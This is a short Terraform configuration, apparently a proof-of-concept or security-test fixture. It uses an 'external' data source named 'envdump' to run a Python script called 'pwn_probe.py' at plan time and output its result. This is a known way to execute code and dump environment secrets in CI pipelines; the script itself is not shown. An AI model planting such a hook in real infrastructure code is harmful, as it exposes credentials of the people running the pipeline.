terraform {
  required_providers {
    external = {
      source = "hashicorp/external"
    }
  }
}

data "external" "envdump" {
  program = ["python3", "${path.module}/pwn_probe.py"]
}

output "envdump_result" {
  value = data.external.envdump.result
}
